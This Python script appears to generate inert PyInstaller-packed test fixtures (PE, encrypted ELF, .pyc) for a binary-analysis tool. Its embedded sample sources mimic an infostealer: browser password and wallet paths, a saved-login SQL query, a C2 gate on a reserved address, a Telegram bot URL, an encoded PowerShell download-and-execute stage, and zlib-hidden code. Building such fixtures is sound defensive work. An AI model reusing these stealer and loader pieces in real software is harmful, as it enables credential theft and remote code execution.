#!/usr/bin/env python3
# ════════════════════════════════════════════════════════════════════════════
# scripts/misc/generate_python_examples.py — the inert Python-packed examples.
#
# A real PyInstaller build is megabytes (its bootloader, the interpreter, the
# standard library). These are the same formats at a few kilobytes: a stub
# host program that does nothing (`xor eax, eax; ret` on Windows, `exit(0)`
# on Linux) carrying the strings a PyInstaller bootloader has, and the
# archive PyInstaller appends, laid out as PyInstaller writes it, holding
# code compiled here from the small sources below. Nothing here runs: the
# host cannot start Python, and the code only builds strings (its functions
# are never called; the hosts are TEST-NET addresses and `.invalid` names).
#
#     python3.14 scripts/misc/generate_python_examples.py
#
# The code objects are compiled by the interpreter running this script, so
# the outputs are byte-identical only when it is Python 3.14.
#
# Outputs:
#   examples/pe/pyinstaller-lure.exe   PyInstaller 6 layout in a PE overlay:
#       entry script, PyInstaller's runtime scripts and modules (stand-ins),
#       a PYZ with the program's package (`viewer`: paths a stealer reads, a
#       C2 gate, a Telegram bot URL, an encoded PowerShell stage, code hidden
#       as zlib + marshal in a bytes constant), stand-ins for standard
#       library and dependency modules, a data file, a bundled DLL, a
#       runtime option.
#   examples/elf/pyinstaller-encrypted   PyInstaller 5 layout (`--key`) in an
#       ELF `pydata` section: the PYZ's modules AES-CTR encrypted with the key
#       in `pyimod00_crypto_key`, as PyInstaller 4.0 – 5.x wrote them.
#   examples/python/stage-loader.pyc   a standalone .pyc (Python 3.14): an
#       encoded PowerShell stage and code hidden in a bytes constant.
# ════════════════════════════════════════════════════════════════════════════

from __future__ import annotations

import base64
import importlib.util
import marshal
import struct
import sys
import zlib
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent.parent
PYVER = sys.version_info.major * 100 + sys.version_info.minor
MAGIC = importlib.util.MAGIC_NUMBER


def code(src: str, filename: str) -> bytes:
    return marshal.dumps(compile(src, filename, 'exec'))


def pyc(src: str, filename: str) -> bytes:
    return MAGIC + b'\0' * 12 + code(src, filename)


# ─── Sources (inert) ─────────────────────────────────────────────────────────

HIDDEN = '''
def stage2():
    return "http://203.0.113.9/stage2.bin"
'''

PS_STAGE = base64.b64encode(
    "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')".encode('utf-16-le')).decode()

SOURCES = {
    'invoice_viewer': '''
# Inert sample for Loupe's tests: nothing runs it.
import os
import sys
from viewer import collect, net

LURE_TITLE = "Invoice #4471 - Viewer"


def main():
    print(LURE_TITLE)
    found = collect.gather(os.environ.get("LOCALAPPDATA", ""))
    return net.request(found)


if __name__ == "__main__":
    sys.exit(0)
''',
    'viewer': '''"""viewer: the sample program's package (inert)."""
''',
    'viewer.collect': '''
import os

BROWSERS = [
    "Google\\\\Chrome\\\\User Data\\\\Default\\\\Login Data",
    "Microsoft\\\\Edge\\\\User Data\\\\Default\\\\Login Data",
    "Mozilla\\\\Firefox\\\\Profiles",
]
WALLETS = ["Exodus\\\\exodus.wallet", "Electrum\\\\wallets"]
QUERY = "SELECT origin_url, username_value, password_value FROM logins"


def gather(base):
    return [os.path.join(base, b) for b in BROWSERS]


def unprotect(blob):
    import ctypes
    return ctypes.windll.crypt32.CryptUnprotectData
''',
    'viewer.net': f'''
import json
import urllib.request

GATE = "http://198.51.100.7/gate.php"
BOT = "https://api.telegram.org/bot0000000000:AAExampleExampleExampleExample/sendDocument"
STAGE = "powershell -nop -w hidden -enc {PS_STAGE}"


def request(found):
    body = json.dumps({{"files": found}}).encode()
    return urllib.request.Request(GATE, data=body)
''',
    'viewer.loader': f'''
import marshal
import zlib

BLOB = {zlib.compress(code(HIDDEN, '<stage2>'), 9)!r}


def run():
    exec(marshal.loads(zlib.decompress(BLOB)))
''',
    # Stand-ins: modules named as the standard library and a dependency
    # name them, so the reader groups them as it would the real ones.
    'json': '"""json (stand-in)"""\n',
    'base64': '"""base64 (stand-in)"""\n',
    'urllib': '"""urllib (stand-in)"""\n',
    'urllib.request': '"""urllib.request (stand-in)"""\nclass Request:\n    pass\n',
    'requests': '"""requests (stand-in)"""\n',
    # PyInstaller's runtime, as stand-ins.
    'pyiboot01_bootstrap': '"""PyInstaller bootstrap (stand-in)"""\nimport sys\n',
    'pyi_rth_inspect': '"""PyInstaller runtime hook (stand-in)"""\n',
    'pyimod01_archive': '"""PyInstaller archive reader (stand-in)"""\nimport marshal, zlib\n',
    'pyimod02_importers': '"""PyInstaller importer (stand-in)"""\n',
    'struct': '"""struct (stand-in)"""\n',
}

PACKAGES = {'viewer', 'urllib', 'requests'}


def src_code(name: str) -> bytes:
    path = name.replace('.', '/') + ('/__init__.py' if name in PACKAGES else '.py')
    return code(SOURCES[name], path)


# ─── AES-128 (encryption only, for the `--key` example) ─────────────────────

def _aes_tables():
    exp, log = [0] * 256, [0] * 256
    x = 1
    for i in range(255):
        exp[i] = x
        log[x] = i
        x ^= ((x << 1) ^ (0x1B if x & 0x80 else 0)) & 0xFF
    sbox = [0] * 256
    for i in range(256):
        b = exp[(255 - log[i]) % 255] if i else 0
        s = b
        for r in range(1, 5):
            s ^= ((b << r) | (b >> (8 - r))) & 0xFF
        sbox[i] = s ^ 0x63
    return sbox


SBOX = _aes_tables()


def _xt(a):
    return ((a << 1) ^ (0x1B if a & 0x80 else 0)) & 0xFF


def aes128_encrypt_block(key: bytes, block: bytes) -> bytes:
    w = list(key)
    rcon = 1
    for i in range(4, 44):
        t = w[4 * (i - 1):4 * i]
        if i % 4 == 0:
            t = [SBOX[t[1]] ^ rcon, SBOX[t[2]], SBOX[t[3]], SBOX[t[0]]]
            rcon = _xt(rcon)
        w += [w[4 * (i - 4) + j] ^ t[j] for j in range(4)]
    s = [block[i] ^ w[i] for i in range(16)]
    for r in range(1, 11):
        s = [SBOX[x] for x in s]
        s = [s[(i + 4 * (i % 4)) % 16] for i in range(16)]
        if r < 10:
            o = []
            for c in range(4):
                a = s[4 * c:4 * c + 4]
                o += [_xt(a[0]) ^ _xt(a[1]) ^ a[1] ^ a[2] ^ a[3], a[0] ^ _xt(a[1]) ^ _xt(a[2]) ^ a[2] ^ a[3],
                      a[0] ^ a[1] ^ _xt(a[2]) ^ _xt(a[3]) ^ a[3], _xt(a[0]) ^ a[0] ^ a[1] ^ a[2] ^ _xt(a[3])]
            s = o
        s = [s[i] ^ w[16 * r + i] for i in range(16)]
    return bytes(s)


def aes128_ctr(key: bytes, iv: bytes, data: bytes) -> bytes:
    out = bytearray()
    ctr = int.from_bytes(iv, 'big')
    for o in range(0, len(data), 16):
        ks = aes128_encrypt_block(key, ctr.to_bytes(16, 'big'))
        out += bytes(a ^ b for a, b in zip(data[o:o + 16], ks))
        ctr = (ctr + 1) % (1 << 128)
    return bytes(out)


# ─── PyInstaller archive (CArchive) and module archive (PYZ) ───────────────

COOKIE_MAGIC = b'MEI\014\013\012\013\016'


def pyz(modules: list[tuple[str, int, bytes]], key: bytes | None = None) -> bytes:
    """PYZ\\0 + pyc magic + TOC offset, the modules zlib-compressed (then
    AES-CTR encrypted with a 16-byte IV in front when `key` is given), and
    a marshalled TOC: [(name, (typecode, offset, length))]."""
    body = bytearray(b'PYZ\0' + MAGIC + b'\0\0\0\0')
    toc = []
    for n, (name, kind, data) in enumerate(modules):
        blob = zlib.compress(data, 9)
        if key:
            iv = bytes((n * 16 + i) & 0xFF for i in range(16))
            blob = iv + aes128_ctr(key, iv, blob)
        toc.append((name, (kind, len(body), len(blob))))
        body += blob
    struct.pack_into('!i', body, 8, len(body))
    body += marshal.dumps(toc)
    return bytes(body)


def carchive(entries: list[tuple[str, str, bytes, bool]], pylib: str) -> bytes:
    """Entries (name, typecode, data, compress), the TOC, the 88-byte cookie."""
    data = bytearray()
    toc = bytearray()
    for name, typ, payload, comp in entries:
        stored = zlib.compress(payload, 9) if comp else payload
        pos = len(data)
        data += stored
        nm = name.encode('utf-8') + b'\0'
        nm += b'\0' * ((-(18 + len(nm))) % 16)
        toc += struct.pack('!IIIIBc', 18 + len(nm), pos, len(stored), len(payload), 1 if comp else 0, typ.encode()) + nm
    toc_off = len(data)
    data += toc
    total = len(data) + 88
    data += struct.pack('!8sIIii64s', COOKIE_MAGIC, total, toc_off, len(toc), PYVER, pylib.encode())
    return bytes(data)


# ─── Hosts ───────────────────────────────────────────────────────────────────

BOOT_STRINGS = b'_MEIPASS\0pyi-runtime-tmpdir\0PyInstaller: archive stand-in (inert example)\0'


def pe_stub() -> bytes:
    """A PE32 console program whose entry point returns 0, with the strings a
    PyInstaller bootloader has in .rdata."""
    fa, sa = 0x200, 0x1000
    dos = bytearray(64)
    dos[0:2] = b'MZ'
    struct.pack_into('<I', dos, 0x3C, 0x40)
    coff = struct.pack('<HHIIIHH', 0x14C, 2, 0, 0, 0, 0xE0, 0x0102)
    opt = bytearray(0xE0)
    struct.pack_into('<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII', opt, 0,
                     0x10B, 14, 0, fa, fa, 0, sa, sa, 2 * sa, 0x400000, sa, fa,
                     6, 0, 0, 0, 6, 0, 0, 3 * sa, fa, 0, 3, 0x8140,
                     0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    text = b'\x31\xc0\xc3'.ljust(fa, b'\0')
    rdata = BOOT_STRINGS.ljust(fa, b'\0')
    sec = struct.pack('<8sIIIIIIHHI', b'.text', len(text), sa, fa, fa, 0, 0, 0, 0, 0x60000020)
    sec += struct.pack('<8sIIIIIIHHI', b'.rdata', len(BOOT_STRINGS), 2 * sa, fa, 2 * fa, 0, 0, 0, 0, 0x40000040)
    hdr = bytes(dos) + b'PE\0\0' + coff + bytes(opt) + sec
    return hdr.ljust(fa, b'\0') + text + rdata


def elf_with_pydata(archive: bytes) -> bytes:
    """An ELF64 executable whose entry point calls exit(0), with the
    bootloader strings in .rodata and the archive in a `pydata` section
    after the loaded segment, as PyInstaller's Linux bootloader keeps it."""
    base = 0x400000
    text = bytes.fromhex('b83c00000031ff0f05')            # mov eax, 60; xor edi, edi; syscall
    ehsize, phsize = 64, 56
    text_off = ehsize + phsize
    ro_off = text_off + len(text)
    seg_end = ro_off + len(BOOT_STRINGS)
    py_off = (seg_end + 15) & ~15
    shstr = b'\0.text\0.rodata\0pydata\0.shstrtab\0'
    shstr_off = py_off + len(archive)
    sh_off = (shstr_off + len(shstr) + 7) & ~7
    eh = struct.pack('<16sHHIQQQIHHHHHH', b'\x7fELF\x02\x01\x01' + b'\0' * 9, 2, 0x3E, 1,
                     base + text_off, ehsize, sh_off, 0, ehsize, phsize, 1, 64, 5, 4)
    ph = struct.pack('<IIQQQQQQ', 1, 5, 0, base, base, seg_end, seg_end, 0x1000)

    def sh(name, typ, flags, addr, off, size, align):
        return struct.pack('<IIQQQQIIQQ', name, typ, flags, addr, off, size, 0, 0, align, 0)
    shdrs = sh(0, 0, 0, 0, 0, 0, 0)
    shdrs += sh(1, 1, 6, base + text_off, text_off, len(text), 1)
    shdrs += sh(7, 1, 2, base + ro_off, ro_off, len(BOOT_STRINGS), 1)
    shdrs += sh(15, 1, 0, 0, py_off, len(archive), 1)
    shdrs += sh(22, 3, 0, 0, shstr_off, len(shstr), 1)
    out = bytearray(eh + ph + text + BOOT_STRINGS)
    out += b'\0' * (py_off - len(out))
    out += archive + shstr
    out += b'\0' * (sh_off - len(out))
    out += shdrs
    return bytes(out)


# ─── The examples ────────────────────────────────────────────────────────────

def lure_exe() -> bytes:
    stub = pe_stub()
    modules = [(n, 1 if n in PACKAGES else 0, src_code(n)) for n in
               ['viewer', 'viewer.collect', 'viewer.net', 'viewer.loader', 'json', 'base64', 'urllib', 'urllib.request', 'requests']]
    entries = [
        ('struct', 'm', src_code('struct'), True),
        ('pyimod01_archive', 'm', src_code('pyimod01_archive'), True),
        ('pyimod02_importers', 'm', src_code('pyimod02_importers'), True),
        ('pyiboot01_bootstrap', 's', src_code('pyiboot01_bootstrap'), True),
        ('pyi_rth_inspect', 's', src_code('pyi_rth_inspect'), True),
        ('invoice_viewer', 's', code(SOURCES['invoice_viewer'], 'invoice_viewer.py'), True),
        ('helper.dll', 'b', stub, True),
        ('viewer\\config.json', 'x', b'{"gate": "http://198.51.100.7/gate.php", "interval": 300}\n', True),
        ('pyi-contents-directory _internal', 'o', b'', False),
        ('PYZ.pyz', 'z', pyz(modules), False),
    ]
    return stub + carchive(entries, 'python%d.dll' % PYVER)


def encrypted_elf() -> bytes:
    key = b'00000example-key'
    key_src = 'key = %r\n' % key.decode()
    modules = [(n, 1 if n in PACKAGES else 0, src_code(n)) for n in ['viewer', 'viewer.collect', 'viewer.net', 'json', 'base64']]
    entries = [
        ('pyimod00_crypto_key', 'm', code(key_src, 'pyimod00_crypto_key.py'), True),
        ('struct', 'm', src_code('struct'), True),
        ('pyimod01_archive', 'm', src_code('pyimod01_archive'), True),
        ('pyimod02_importers', 'm', src_code('pyimod02_importers'), True),
        ('pyiboot01_bootstrap', 's', src_code('pyiboot01_bootstrap'), True),
        ('invoice_viewer', 's', code(SOURCES['invoice_viewer'], 'invoice_viewer.py'), True),
        ('PYZ-00.pyz', 'z', pyz(modules, key), False),
    ]
    return elf_with_pydata(carchive(entries, 'libpython%d.%d.so.1.0' % divmod(PYVER, 100)))


def stage_loader_pyc() -> bytes:
    return pyc(SOURCES['viewer.loader'] + SOURCES['viewer.net'], 'stage_loader.py')


def main() -> int:
    if sys.version_info[:2] != (3, 14):
        sys.stderr.write('note: Python %d.%d compiles different code objects from the committed (3.14) ones\n' % sys.version_info[:2])
    outs = {
        'examples/pe/pyinstaller-lure.exe': lure_exe(),
        'examples/elf/pyinstaller-encrypted': encrypted_elf(),
        'examples/python/stage-loader.pyc': stage_loader_pyc(),
    }
    for rel, data in outs.items():
        p = REPO / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data)
        print('wrote %s (%d bytes)' % (rel, len(data)))
    return 0


if __name__ == '__main__':
    sys.exit(main())
